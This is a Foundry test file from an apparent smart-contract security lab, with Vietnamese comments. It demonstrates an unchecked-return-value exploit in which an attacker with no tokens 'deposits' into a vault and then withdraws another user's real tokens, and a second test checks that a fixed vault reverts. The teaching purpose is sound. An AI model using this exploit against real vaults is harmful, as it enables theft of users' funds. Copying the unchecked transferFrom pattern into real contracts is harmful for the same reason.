// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {Test} from "forge-std/Test.sol";
import {SilentToken} from "../src/lab3-unchecked-return/SilentToken.sol";
import {TokenVault, IToken} from "../src/lab3-unchecked-return/TokenVault.sol";
import {TokenVaultFixed, IToken as ITokenFixed} from "../src/lab3-unchecked-return/TokenVaultFixed.sol";

contract Lab3UncheckedReturnTest is Test {
    SilentToken token;
    TokenVault vault;
    address alice = makeAddr("alice");
    address attacker = makeAddr("attacker");

    function setUp() public {
        token = new SilentToken();
        vault = new TokenVault(IToken(address(token)));

        // Alice co 100 token va gui het vao vault
        token.mint(alice, 100);
        vm.startPrank(alice);
        token.approve(address(vault), 100);
        vault.deposit(100);
        vm.stopPrank();
        // attacker co 0 token
    }

    function test_AttackWorksOnVulnerable() public {
        // Attacker khong co token va khong approve gi ca, nen
        // SilentToken.transferFrom se tra ve false (khong revert).
        // Vault khong kiem tra gia tri tra ve nay nen van cong khong
        // deposits[attacker] += 100 du khong co token nao thuc su chuyen vao.
        vm.prank(attacker);
        vault.deposit(100);

        // Dung "so du ao" do, attacker rut duoc 100 token that cua vault,
        // chinh la token Alice da gui that truoc do.
        vm.prank(attacker);
        vault.withdraw(100);

        assertEq(token.balanceOf(attacker), 100);
    }

    function test_AttackFailsOnFixed() public {
        TokenVaultFixed vaultFixed = new TokenVaultFixed(ITokenFixed(address(token)));

        token.mint(alice, 100);
        vm.startPrank(alice);
        token.approve(address(vaultFixed), 100);
        vaultFixed.deposit(100);
        vm.stopPrank();

        // Vault da sua se require(token.transferFrom(...)) phai thanh cong,
        // nen deposit cua attacker (khong co token) phai revert ngay.
        vm.prank(attacker);
        vm.expectRevert("Transfer failed");
        vaultFixed.deposit(100);
    }
}
